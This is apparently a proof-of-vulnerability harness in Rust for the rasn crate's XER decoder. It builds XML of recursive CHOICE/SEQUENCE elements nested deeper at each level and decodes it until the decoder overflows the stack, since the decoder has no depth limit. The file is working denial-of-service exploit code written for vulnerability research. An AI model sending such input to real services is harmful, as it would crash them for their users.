// PoV: rasn / xer — nested recursive CHOICE as XER (XML) `<sequence><id>1</id><next>...`; XER decoder has no remaining_depth check
// Amplifier: nested recursive CHOICE as XER (XML) `<sequence><id>1</id><next>...`; XER decoder has no remaining_depth check
// Expected terminal signal: stack overflow (StackOverflow analog).
//
//   cargo run --release --bin pov-01-xer        # escalate

fn generate(n: u64) -> Vec<u8> {
    let n = n as usize;
    let open = "<sequence><id>1</id><next>";
    let close = "</next></sequence>";
    let mut s = String::with_capacity(n * (open.len() + close.len()) + 64);
    s.push_str("<RecursiveChoice>");
    for _ in 0..n {
        s.push_str(open);
    }
    s.push_str("<id>0</id>");
    for _ in 0..n {
        s.push_str(close);
    }
    s.push_str("</RecursiveChoice>");
    s.into_bytes()
}

fn consume(data: &[u8]) -> Result<(), String> {
    #[allow(non_camel_case_types, non_snake_case, unused)]
    mod rm {
        use rasn::prelude::*;
        #[derive(AsnType, Debug, Clone, Decode, Encode, PartialEq, Eq, Hash)]
        #[rasn(choice, automatic_tags)]
        pub enum RecursiveChoice {
            id(Integer),
            sequence(RecursiveSequence),
        }
        #[derive(AsnType, Debug, Clone, Decode, Encode, PartialEq, Eq, Hash)]
        #[rasn(automatic_tags)]
        pub struct RecursiveSequence {
            pub id: Integer,
            pub next: Option<Box<RecursiveChoice>>,
        }
    }
    match rasn::xer::decode::<rm::RecursiveChoice>(data) {
        Ok(_v) => Ok(()),
        Err(e) => Err(e.to_string()),
    }
}

// --- self-contained escalation runtime (matches the ttt2.0 PoV output protocol) ---
use std::io::Write;
use std::time::Instant;

fn bounded(msg: &str) -> String {
    let lines: Vec<&str> = msg.lines().take(40).collect();
    lines.join("\n")
}

fn escalate<G, C>(generate: G, consume: C)
where
    G: Fn(u64) -> Vec<u8>,
    C: Fn(&[u8]) -> Result<(), String>,
{
    // 60s watchdog: a background thread prints the terminal lines and exits.
    std::thread::spawn(|| {
        std::thread::sleep(std::time::Duration::from_secs(60));
        println!("timeout reached");
        let _ = std::io::stdout().flush();
        std::process::exit(3);
    });
    let mut level: u64 = 1;
    loop {
        println!("input at level {} started", level);
        let _ = std::io::stdout().flush();
        let t0 = Instant::now();
        let data = generate(level);
        let gen_us = t0.elapsed().as_micros();
        let t1 = Instant::now();
        // A recoverable Err is a benign per-level domain error (a guard): report and continue.
        // A stack overflow / allocation failure aborts the process uncaught (the real finding).
        match consume(&data) {
            Ok(()) => {
                let load_us = t1.elapsed().as_micros();
                println!(
                    "input at level {} is {} bytes, generated in {}ms and consumed in {}ms",
                    level, data.len(), gen_us, load_us
                );
            }
            Err(e) => {
                println!("--- other exception stacktrace started here --- ");
                println!("at input level {} (consumption)", level);
                println!("{}", bounded(&e));
                println!("--- other exception stacktrace ends here --- ");
            }
        }
        let _ = std::io::stdout().flush();
        level = level.saturating_mul(2);
    }
}

fn main() {
    escalate(generate, consume);
}
